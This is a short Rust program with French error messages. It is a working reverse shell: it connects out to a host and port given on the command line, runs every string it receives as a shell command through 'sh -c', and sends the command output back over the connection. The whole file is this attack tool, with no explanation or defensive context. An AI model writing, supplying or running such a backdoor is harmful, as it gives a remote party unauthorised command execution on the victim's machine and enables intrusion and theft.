use std::env;
use std::io::{Read, Write};
use std::net::TcpStream;
use std::process::{Command, Stdio};

fn main() {
    let args: Vec<String> = env::args().collect();
    if args.len() < 3 {
        eprintln!("Usage: {} <host> <port>", args[0]);
        std::process::exit(1);
    }
    let addr = format!("{}:{}", args[1], args[2]);
    let mut stream = TcpStream::connect(&addr).expect("Connexion impossible");
    let mut buf = [0u8; 1024];
    loop {
        let n = match stream.read(&mut buf) {
            Ok(0) | Err(_) => break,
            Ok(n) => n,
        };
        let cmd = String::from_utf8_lossy(&buf[..n]).trim().to_string();
        if cmd == "exit" { break; }
        let output = Command::new("sh")
            .arg("-c")
            .arg(&cmd)
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .output();
        match output {
            Ok(out) => {
                let _ = stream.write_all(&out.stdout);
                let _ = stream.write_all(&out.stderr);
            }
            Err(e) => { let _ = write!(stream, "Erreur: {e}\n"); }
        }
    }
}
